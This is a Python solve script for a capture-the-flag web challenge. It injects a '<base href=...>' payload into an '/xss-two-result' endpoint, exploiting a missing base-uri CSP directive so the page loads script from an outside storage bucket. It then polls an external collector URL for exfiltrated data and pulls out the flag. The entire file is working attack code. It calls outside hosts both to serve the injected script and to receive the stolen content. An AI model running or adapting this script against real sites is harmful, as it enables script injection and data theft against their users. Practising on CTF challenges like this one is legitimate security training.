#!/usr/bin/env python3
import argparse
import json
import re
import sys
import time

import requests


DEFAULT_BASE_URL = "https://storage.googleapis.com/niru-test-assets/"
DEFAULT_PULL_URL = "https://pop-recent-file-808630243113.us-west1.run.app"
FLAG_RE = re.compile(r"CTF\{[^}\r\n]+\}")


def normalize_base_url(base_url):
    if not base_url.endswith("/"):
        return base_url + "/"
    return base_url


def build_payload(base_url):
    return f'<base href="{normalize_base_url(base_url)}">'


def find_flag(value):
    if isinstance(value, str):
        match = FLAG_RE.search(value)
        if match:
            return match.group(0)
        try:
            value = json.loads(value)
        except Exception:
            return None

    if isinstance(value, dict):
        for nested in value.values():
            flag = find_flag(nested)
            if flag:
                return flag
        return None

    if isinstance(value, list):
        for nested in value:
            flag = find_flag(nested)
            if flag:
                return flag

    return None


def is_empty_pull_response(response):
    body = response.text.strip()
    if response.status_code == 204:
        return True
    if response.status_code == 404 and "No objects found" in body:
        return True
    if not body:
        return True
    try:
        data = response.json()
    except Exception:
        return False
    return data.get("ok") is False and data.get("error") == "No objects found"


def submit_payload(session, challenge_url, payload):
    endpoint = challenge_url.rstrip("/") + "/xss-two-result"
    response = session.post(
        endpoint,
        data={"payload": payload},
        timeout=15,
    )
    response.raise_for_status()
    return response


def wait_for_flag(pull_url, timeout, poll_interval):
    deadline = time.time() + timeout

    while time.time() < deadline:
        response = requests.get(pull_url, timeout=15)
        if is_empty_pull_response(response):
            time.sleep(poll_interval)
            continue

        flag = find_flag(response.text)
        if flag:
            return flag

        time.sleep(poll_interval)

    raise TimeoutError("Timed out waiting for a flag from the collector.")


def parse_args():
    parser = argparse.ArgumentParser(
        description="Solve web-tutorial-2 by abusing the missing base-uri CSP directive."
    )
    parser.add_argument("challenge_url", help="Base challenge URL, for example https://host")
    parser.add_argument(
        "--base-url",
        default=DEFAULT_BASE_URL,
        help="Base URL that serves test.js. Must end in / or will be normalized.",
    )
    parser.add_argument(
        "--pull-url",
        default=DEFAULT_PULL_URL,
        help="Collector endpoint that returns the newest stored exfiltrated message.",
    )
    parser.add_argument(
        "--timeout",
        type=float,
        default=45,
        help="How long to wait for the flag after submission.",
    )
    parser.add_argument(
        "--poll-interval",
        type=float,
        default=2,
        help="Seconds between collector polls.",
    )
    parser.add_argument(
        "--no-poll",
        action="store_true",
        help="Only submit the payload and print it instead of polling for the flag.",
    )
    return parser.parse_args()


def main():
    args = parse_args()
    payload = build_payload(args.base_url)

    print(f"[+] Payload: {payload}")
    print(f"[+] Submitting to {args.challenge_url.rstrip('/')}/xss-two-result")

    session = requests.Session()
    try:
        response = submit_payload(session, args.challenge_url, payload)
    except requests.RequestException as exc:
        print(f"[-] Submission failed: {exc}", file=sys.stderr)
        return 1

    print(f"[+] Submission status: {response.status_code}")

    if args.no_poll:
        return 0

    print(f"[+] Polling collector: {args.pull_url}")
    try:
        flag = wait_for_flag(args.pull_url, args.timeout, args.poll_interval)
    except Exception as exc:
        print(f"[-] Flag retrieval failed: {exc}", file=sys.stderr)
        return 1

    print(f"[+] Flag: {flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
